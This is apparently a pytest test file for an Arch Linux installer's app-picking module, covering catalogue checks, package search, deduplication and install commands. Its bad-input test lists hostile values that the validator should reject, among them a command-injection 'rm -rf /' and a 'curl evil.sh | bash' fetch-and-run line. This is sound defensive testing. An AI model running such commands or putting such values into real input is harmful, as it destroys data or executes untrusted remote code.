import io
import json
import subprocess
import tarfile

import pytest

import apps
import checks
import engine
from test_engine import CFG, calls


def test_catalogue_entries_are_valid_picks():
    cat = apps.catalogue()
    keys = [a["key"] for a in cat]
    assert len(keys) == len(set(keys))
    sections = {s["id"] for s in apps.SECTIONS}
    for a in cat:
        assert apps.pick_error({"source": a["source"], "pkg": a["pkg"], "name": a["name"]}) == ""
        assert a["section"] in sections
    assert {a["key"] for a in cat if a["featured"]} == {"korimako", "quadra"}


@pytest.mark.parametrize("pick", [
    {"source": "pacman", "pkg": "-Syu"},
    {"source": "pacman", "pkg": "steam; rm -rf /"},
    {"source": "aur", "pkg": "--asroot"},
    {"source": "flatpak", "pkg": "spotify"},
    {"source": "flatpak", "pkg": "--user.com.x"},
    {"source": "script", "pkg": "curl evil.sh | bash"},
    {"source": "snap", "pkg": "spotify"},
    {"source": "pacman", "pkg": 5},
    "steam",
])
def test_bad_picks_are_refused(pick):
    with pytest.raises(ValueError):
        apps.clean_picks([pick])


def test_clean_picks_dedupes_and_caps():
    p = {"source": "pacman", "pkg": "steam", "name": "Steam"}
    assert apps.clean_picks([p, dict(p)]) == [p]
    assert apps.clean_picks(None) == []
    with pytest.raises(ValueError):
        apps.clean_picks([{"source": "pacman", "pkg": f"p{i}"} for i in range(apps.MAX_PICKS + 1)])


def test_validate_config_carries_apps():
    cfg = dict(CFG, apps=[{"source": "flatpak", "pkg": "com.spotify.Client", "name": "Spotify"}])
    assert checks.validate_config(cfg)["apps"][0]["pkg"] == "com.spotify.Client"
    with pytest.raises(checks.ConfigError):
        checks.validate_config(dict(CFG, apps=[{"source": "script", "pkg": "nope"}]))


def _db(entries):
    buf = io.BytesIO()
    with tarfile.open(fileobj=buf, mode="w:gz") as t:
        for name, ver, desc in entries:
            data = f"%NAME%\n{name}\n\n%VERSION%\n{ver}\n\n%DESC%\n{desc}\n\n".encode()
            info = tarfile.TarInfo(f"{name}-{ver}/desc")
            info.size = len(data)
            t.addfile(info, io.BytesIO(data))
    return buf.getvalue()


def test_pacman_index_search_ranks_exact_first():
    blob = _db([("ghostty", "1.2-1", "Fast terminal"), ("ghostty-shell-integration", "1.2-1", "Shell bits"),
                ("kitty", "0.4-1", "Terminal, works with ghostty themes")])
    rows = apps.parse_db(blob, "extra")
    assert {r["pkg"] for r in rows} == {"ghostty", "ghostty-shell-integration", "kitty"}
    idx = apps.PacmanIndex(fetch=lambda url, *a, **k: blob, mirror_url="https://m/$repo/os/$arch")
    idx.load()
    hits = idx.search("ghostty")
    assert hits[0]["pkg"] == "ghostty"
    assert [h["pkg"] for h in hits].index("kitty") > [h["pkg"] for h in hits].index("ghostty-shell-integration")


def test_merge_dedupes_and_prefers_curated():
    a = {"source": "pacman", "pkg": "vlc", "rank": -1}
    b = {"source": "pacman", "pkg": "vlc", "rank": 0}
    c = {"source": "aur", "pkg": "vlc-git", "rank": 0}
    assert apps.merge([b, c], [a]) == [a, c]


def test_install_apps_runs_each_source(monkeypatch, tmp_path):
    seen = []

    def fake_run(cmd, **kw):
        seen.append(cmd)
        return subprocess.CompletedProcess(cmd, 1 if "obs-studio" in cmd else 0, "", "boom")

    monkeypatch.setattr(engine.subprocess, "run", fake_run)
    monkeypatch.setattr(engine, "DRY", False)
    monkeypatch.setattr(engine, "MNT", str(tmp_path))
    picks = apps.clean_picks([
        {"source": "pacman", "pkg": "steam", "name": "Steam"},
        {"source": "pacman", "pkg": "obs-studio", "name": "OBS Studio"},
        {"source": "flatpak", "pkg": "com.spotify.Client", "name": "Spotify"},
        {"source": "aur", "pkg": "visual-studio-code-bin", "name": "VS Code"},
        {"source": "script", "pkg": "quadra", "name": "Quadra"},
    ])
    seen.clear()
    failed = engine.install_apps(picks, "kiri")
    assert failed == ["OBS Studio"]
    flat = [" ".join(c) for c in seen]
    assert any("pacman -S --needed --noconfirm steam obs-studio" in c for c in flat)
    assert any(c.endswith("--noconfirm steam") for c in flat)
    assert any("flatpak install --system --noninteractive -y flathub com.spotify.Client" in c for c in flat)
    aur = next(c for c in seen if "tawaki" in c)
    assert aur[aur.index("runuser") + 2] == "kiri"
    quadra = next(c for c in seen if "bash" in c)
    assert quadra[-1] == apps.SCRIPTS["quadra"] and "kiri" in quadra
    assert not (tmp_path / "etc/sudoers.d/99-rawaru-apps").exists()


def test_no_picks_means_no_commands(calls):
    assert engine.install_apps([], "kiri") == []
    assert calls == []


def test_dry_install_with_apps(monkeypatch, capsys):
    monkeypatch.setattr(engine.time, "sleep", lambda s: None)
    monkeypatch.setattr(engine, "DRY", False)
    monkeypatch.setattr(engine.sys, "argv", ["engine.py", "--dry-run", "-"])
    cfg = dict(CFG, apps=[{"source": "pacman", "pkg": "ghostty", "name": "Ghostty"}])
    monkeypatch.setattr(engine.sys, "stdin", io.StringIO(json.dumps(cfg)))
    monkeypatch.setattr(engine, "SERVICES", list(engine.SERVICES))
    engine.main()
    out = capsys.readouterr().out
    assert "Installing your apps" in out
    assert "--noconfirm ghostty" in out
    assert out.index("Installing your apps") < out.index("Building the boot image")
    assert json.loads(out.splitlines()[-1])["done"] is True
